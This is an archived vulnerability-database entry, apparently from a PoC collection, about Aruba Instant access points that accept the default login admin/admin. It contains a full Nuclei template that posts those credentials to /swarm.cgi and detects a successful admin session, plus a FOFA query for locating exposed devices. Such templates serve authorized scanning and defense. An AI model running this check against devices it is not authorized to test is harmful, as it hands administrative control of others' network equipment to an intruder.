---
title: 'aruba-instant-default-login: Aruba Instant - Default Login'
cve: ''
severity: 高危
type: ''
vendor: arubanetworks
product: Aruba Instant
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/aruba-instant-default-login.yaml
biupoc_url: https://poc.biu.life/ti/OmoWaDwJZQ-TJ_WAI73-G9893sknCAmgpvAvHTRQ1tZF-IXl_eNyO3oyVxg3LTLLvgMjHLRg7PD3rCuvga_oHLCfYv-k
references:
- https://www.router-switch.com/faq/aruba-instant-ap-default-login.html
- https://airheads.hpe.com/discussion/the-username-and-password-about-iap
- https://arubanetworking.hpe.com/techdocs/Archived/Instant-AOS-8/Instant_85_WebHelp/Content/instant-ug/prov-iap/login-to-iap-ui.htm
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/aruba-instant-default-login.yaml
- https://community.spiceworks.com/t/aruba-ap225-default-login/306636
- https://arubanetworking.hpe.com/techdocs/InstantWenger_Mobile/Advanced/Content/Instant%20User%20Guide%20-%20volumes/Log_in_to_the_Instant_Us.htm
- https://www.router-switch.com/faq/aruba-instant-on-login-guide.html
- https://s4e.io/tools/aruba-instant-default-login-scanner
---

# aruba-instant-default-login: Aruba Instant - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/OmoWaDwJZQ-TJ_WAI73-G9893sknCAmgpvAvHTRQ1tZF-IXl_eNyO3oyVxg3LTLLvgMjHLRg7PD3rCuvga_oHLCfYv-k) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Aruba Instant
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Aruba Instant is an AP device. The device has a default password, and attackers can control the entire platform through the default password admin/admin vulnerability, and use administrator privileges to operate core functions.

## PoC

```yaml
id: aruba-instant-default-login

info:
  name: Aruba Instant - Default Login
  author: SleepingBag945
  severity: high
  description: |
    Aruba Instant is an AP device. The device has a default password, and attackers can control the entire platform through the default password admin/admin vulnerability, and use administrator privileges to operate core functions.
  reference:
    - https://www.192-168-1-1-ip.co/aruba-networks/routers/179/#:~:text=The%20default%20username%20for%20your,control%20panel%20of%20your%20router.
  classification:
    cpe: cpe:2.3:a:arubanetworks:aruba_instant:*:*:*:*:*:*:*:*
  metadata:
    verified: true
    max-request: 1
    vendor: arubanetworks
    product: aruba_instant
    fofa-query: body="jscripts/third_party/raphael-treemap.min.js" || body="jscripts/third_party/highcharts.src.js"
  tags: aruba,default-login,vuln

http:
  - raw:
      - |
        POST /swarm.cgi  HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        opcode=login&user={{username}}&passwd={{password}}&refresh=false&nocache=0.17699820340903838

    attack: pitchfork
    payloads:
      username:
        - admin
      password:
        - admin
    host-redirects: true
    matchers:
      - type: dsl
        dsl:
          - 'status_code_1 == 200'
          - 'contains(body_1,"name=\"sid") && contains(body_1,"true\">Admin")'
        condition: and
# digest: 4a0a0047304502205f6234aca6a38cbe383cde9421cd0aa802ead6960b2722369679f059e98e5b2b022100ee2f5323429a0d36d8456f52a598941df6c6a7642a501406976028c291882fe0:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aruba-instant-default-login-aruba-instant-default-login.yaml`](../../pocs/2025/2025_aruba-instant-default-login-aruba-instant-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/others/aruba-instant-default-login.yaml
- https://www.router-switch.com/faq/aruba-instant-ap-default-login.html
- https://airheads.hpe.com/discussion/the-username-and-password-about-iap
- https://arubanetworking.hpe.com/techdocs/Archived/Instant-AOS-8/Instant_85_WebHelp/Content/instant-ug/prov-iap/login-to-iap-ui.htm
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/default-logins/others/aruba-instant-default-login.yaml
- https://community.spiceworks.com/t/aruba-ap225-default-login/306636
- https://arubanetworking.hpe.com/techdocs/InstantWenger_Mobile/Advanced/Content/Instant%20User%20Guide%20-%20volumes/Log_in_to_the_Instant_Us.htm
- https://www.router-switch.com/faq/aruba-instant-on-login-guide.html
- https://s4e.io/tools/aruba-instant-default-login-scanner
